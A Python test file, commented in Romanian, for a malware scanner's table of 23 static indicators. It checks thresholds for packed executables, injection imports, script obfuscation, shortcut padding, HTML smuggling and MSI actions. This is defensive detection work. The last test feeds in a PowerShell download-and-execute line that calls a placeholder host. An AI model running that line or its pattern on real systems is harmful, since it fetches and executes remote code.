"""
Tabelul indicatorilor: forma lui și fiecare prag, chiar la margine.

Ce ar strica un tabel greșit, fără să se vadă la rulare:

    1. un câmp redenumit în pdp/ ar face un indicator să citească altceva sau
       să cadă abia pe un fișier real; aici pică testul de legătură;
    2. un prag mutat cu o unitate (> în loc de ≥) ar schimba verdicte la
       margine; aici fiecare prag are cazul care se aprinde și vecinul care nu;
    3. un indicator din altă familie lăsat neevaluat ar lărgi intervalul;
       aici iese stins;
    4. un bloc necitibil ar putea aprinde un indicator definit pe „mai puțin
       de” (importuri < 10 cu zerouri); aici iese stins.
"""

from collections import Counter

import pytest

import pdp
from app.analysis import indicators as ind
from app.analysis.params import Klass
from app.tests.analysis_vectors import make_vector
from pdp.schema import (
    ARCHIVE_ENCRYPTED,
    ARCHIVE_JAR_MANIFEST,
    ARCHIVE_NESTED,
    BLOCK_FIELDS,
    FLAG_EXTENSION_MISMATCH,
    FLAG_TRUNCATED,
    FLAG_UNREADABLE,
    GENERAL_FIELDS,
    HTML_BLOB,
    HTML_CREATE_OBJECT_URL,
    HTML_DOWNLOAD_ATTRIBUTE,
    HTML_MS_SAVE,
    MSI_CUSTOM_ACTION_BITS,
    PE_ENTRY_ANOMALY,
    PE_HDR_SIZE_OF_IMAGE,
    PE_IMP_ALLOC,
    PE_IMP_ANTIDEBUG,
    PE_IMP_DYNAMIC_LOAD,
    PE_IMP_THREAD,
    PE_IMP_WRITE,
    PE_PACKER_SECTION_NAME,
    PE_SECTION_WX,
    Family,
    LnkTarget,
    Signature,
)


def _lit(vector):
    return {name for name, value in ind.evaluate(vector).items() if value}


# --- Forma tabelului ---------------------------------------------------------

def test_there_are_23_indicators_with_unique_ids():
    ids = [indicator.id for indicator in ind.INDICATORS]

    assert len(ids) == 23
    assert len(set(ids)) == 23


def test_the_classes_have_the_decided_sizes():
    classes = Counter(indicator.klass for indicator in ind.INDICATORS)

    assert classes == {
        Klass.BEHAVIOR: 6, Klass.CONCEALMENT: 10, Klass.ANOMALY: 5, Klass.TRUST: 2,
    }


def test_every_structural_indicator_needs_only_the_vector():
    assert {indicator.evidence for indicator in ind.INDICATORS} == {ind.Evidence.T1}


def test_the_groups_have_the_decided_members_of_one_class():
    assert ind.group_members(ind.PE_PACKED) == (
        "pe_entropie_sectiune", "pe_sectiune_wx", "pe_intrare_anormala",
        "pe_nume_ambalator", "pe_importuri_minime",
    )
    assert ind.group_members(ind.SCRIPT_HIDDEN) == ("script_codare", "script_ofuscare")
    assert ind.group_members(ind.YARA) == ()

    groups = {group.id: group for group in ind.GROUPS}
    for indicator in ind.INDICATORS:
        if indicator.group is not None:
            assert indicator.group in groups
            assert indicator.klass is groups[indicator.group].klass


def test_every_indicator_has_a_source():
    assert all(indicator.source.strip() for indicator in ind.INDICATORS)


@pytest.mark.parametrize("indicator", ind.INDICATORS, ids=lambda i: i.id)
def test_every_declared_field_exists_in_the_schema_of_its_families(indicator):
    general = {field.name for field in GENERAL_FIELDS}

    for family in indicator.families:
        available = {ind.HEADER_FLAGS} | general | {
            field.name for field in BLOCK_FIELDS[family]
        }
        assert set(indicator.fields) <= available, (
            f"{indicator.id} declară {indicator.fields}, dar blocul {family.name} "
            f"nu le are pe toate."
        )


def test_a_condition_cannot_read_an_undeclared_field():
    sneaky = ind.Indicator(
        "citeste_pe_ascuns", frozenset({Family.PE}), ind.Evidence.T1,
        Klass.ANOMALY, None, ("import_flags",),
        lambda f: f["import_count"] > 0, "test",
    )

    with pytest.raises(KeyError):
        ind.evaluate(make_vector(Family.PE, import_count=3), [sneaky])


# --- Fiecare prag, cu cazul care se aprinde și vecinul care nu ----------------

EDGES = [
    # (indicatorul, familia, câmpurile care îl aprind, câmpurile care nu)
    ("pe_entropie_sectiune", Family.PE,
     {"section_entropy_max": 7000}, {"section_entropy_max": 6999}),
    ("pe_sectiune_wx", Family.PE,
     {"section_flags": PE_SECTION_WX}, {"section_flags": PE_ENTRY_ANOMALY}),
    ("pe_intrare_anormala", Family.PE,
     {"section_flags": PE_ENTRY_ANOMALY}, {"section_flags": PE_SECTION_WX}),
    ("pe_nume_ambalator", Family.PE,
     {"section_flags": PE_PACKER_SECTION_NAME}, {"section_flags": PE_SECTION_WX}),
    ("pe_importuri_minime", Family.PE,
     {"import_count": 9, "import_flags": PE_IMP_DYNAMIC_LOAD},
     {"import_count": 10, "import_flags": PE_IMP_DYNAMIC_LOAD}),
    ("pe_importuri_minime", Family.PE,
     {"import_count": 0, "import_flags": PE_IMP_DYNAMIC_LOAD},
     {"import_count": 9, "import_flags": 0}),
    ("pe_import_injectare", Family.PE,
     {"import_flags": PE_IMP_ALLOC | PE_IMP_WRITE | PE_IMP_THREAD},
     {"import_flags": PE_IMP_ALLOC | PE_IMP_WRITE}),
    ("pe_import_antidepanare", Family.PE,
     {"import_flags": PE_IMP_ANTIDEBUG}, {"import_flags": PE_IMP_DYNAMIC_LOAD}),
    ("pe_antet_anormal", Family.PE,
     {"header_violations": PE_HDR_SIZE_OF_IMAGE}, {"header_violations": 0}),
    ("pe_semnatura_valida", Family.PE,
     {"signature": Signature.VALID}, {"signature": Signature.UNTRUSTED}),
    ("script_descarcare", Family.SCRIPT,
     {"download_tokens": 1}, {"download_tokens": 0}),
    ("script_executie_dinamica", Family.SCRIPT,
     {"dynamic_exec_tokens": 1}, {"dynamic_exec_tokens": 0}),
    ("script_evaziune", Family.SCRIPT,
     {"evasion_tokens": 1}, {"evasion_tokens": 0}),
    ("script_codare", Family.SCRIPT,
     {"encoding_tokens": 1}, {"encoding_tokens": 0}),
    ("script_codare", Family.SCRIPT,
     {"char_code_tokens": 10}, {"char_code_tokens": 9}),
    ("script_ofuscare", Family.SCRIPT,
     {"escape_density": 200}, {"escape_density": 199}),
    ("script_ofuscare", Family.SCRIPT,
     {"longest_line": 4097}, {"longest_line": 4096}),
    ("lnk_interpretor", Family.LNK,
     {"target_type": LnkTarget.INTERPRETER}, {"target_type": LnkTarget.OTHER_EXECUTABLE}),
    ("lnk_argumente_umplute", Family.LNK,
     {"longest_whitespace_run": 50}, {"longest_whitespace_run": 49}),
    ("html_contrabanda", Family.HTML,
     {"smuggling_flags": HTML_BLOB | HTML_MS_SAVE},
     {"smuggling_flags": HTML_MS_SAVE | HTML_CREATE_OBJECT_URL | HTML_DOWNLOAD_ATTRIBUTE}),
    ("html_contrabanda", Family.HTML,
     {"smuggling_flags": HTML_BLOB | HTML_CREATE_OBJECT_URL | HTML_DOWNLOAD_ATTRIBUTE},
     {"smuggling_flags": HTML_BLOB | HTML_CREATE_OBJECT_URL}),
    ("html_blob_codat", Family.HTML,
     {"longest_base64_run": 8192}, {"longest_base64_run": 8191}),
    ("msi_semnatura_valida", Family.MSI,
     {"signature": Signature.VALID}, {"signature": Signature.BAD_DIGEST}),
    ("arhiva_criptata", Family.ARCHIVE,
     {"archive_flags": ARCHIVE_ENCRYPTED}, {"archive_flags": ARCHIVE_NESTED}),
    ("arhiva_imbricata", Family.ARCHIVE,
     {"archive_flags": ARCHIVE_NESTED}, {"archive_flags": ARCHIVE_JAR_MANIFEST}),
]


@pytest.mark.parametrize(
    "indicator_id, family, lit_fields, dark_fields", EDGES,
    ids=[f"{edge[0]}-{index}" for index, edge in enumerate(EDGES)],
)
def test_the_threshold_is_exactly_where_it_was_decided(
    indicator_id, family, lit_fields, dark_fields,
):
    assert ind.evaluate(make_vector(family, **lit_fields))[indicator_id] is True
    assert ind.evaluate(make_vector(family, **dark_fields))[indicator_id] is False


@pytest.mark.parametrize("action_type", sorted(MSI_CUSTOM_ACTION_BITS))
def test_the_msi_action_types_that_run_code_and_only_those(action_type):
    runs_code = action_type in {2, 5, 6, 18, 21, 22, 34, 37, 38, 50, 53, 54}
    vector = make_vector(
        Family.MSI, custom_action_types=MSI_CUSTOM_ACTION_BITS[action_type],
    )

    assert ind.evaluate(vector)["msi_actiune_executabila"] is runs_code


def test_the_extension_mismatch_flag_lights_its_indicator_in_any_family():
    for family in (Family.PE, Family.MSI, Family.LNK, Family.ARCHIVE):
        assert "extensie_nepotrivita" in _lit(make_vector(family, FLAG_EXTENSION_MISMATCH))

    assert "extensie_nepotrivita" not in _lit(make_vector(Family.PE, FLAG_TRUNCATED))


# --- Familiile și blocul necitibil -------------------------------------------

def test_an_empty_vector_lights_nothing_in_any_family():
    for family in Family:
        assert _lit(make_vector(family)) == set(), family.name


def test_indicators_of_another_family_are_evaluated_and_dark():
    loud_script = make_vector(
        Family.SCRIPT, download_tokens=5, dynamic_exec_tokens=5, evasion_tokens=5,
        encoding_tokens=5, char_code_tokens=50, escape_density=5000, longest_line=9000,
    )
    values = ind.evaluate(loud_script)

    assert set(values) == {indicator.id for indicator in ind.INDICATORS}
    assert all(value is False for name, value in values.items() if not name.startswith("script_"))
    assert all(value is True for name, value in values.items() if name.startswith("script_"))


def test_an_unreadable_block_lights_no_block_indicator_but_keeps_the_header():
    vector = make_vector(Family.PE, FLAG_UNREADABLE | FLAG_EXTENSION_MISMATCH)

    assert _lit(vector) == {"extensie_nepotrivita"}


def test_an_unreadable_block_cannot_light_a_less_than_condition():
    # Un indicator ipotetic, „importuri < 10” fără altă condiție, ar fi adevărat
    # pe zerouri. Regula blocului necitibil îl oprește înainte de condiție.
    eager = ind.Indicator(
        "importuri_putine", frozenset({Family.PE}), ind.Evidence.T1,
        Klass.ANOMALY, None, ("import_count",),
        lambda f: f["import_count"] < 10, "test",
    )

    assert ind.evaluate(make_vector(Family.PE, FLAG_UNREADABLE), [eager]) == {
        "importuri_putine": False,
    }
    assert ind.evaluate(make_vector(Family.PE), [eager]) == {"importuri_putine": True}


# --- Cap la cap, cu extractorul adevărat ---------------------------------------

def test_a_download_and_execute_script_lights_both_behaviours():
    data = b"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')\n"
    vector = pdp.decode_vector(pdp.extract_vector(data, "ps1"))

    assert _lit(vector) == {"script_descarcare", "script_executie_dinamica"}
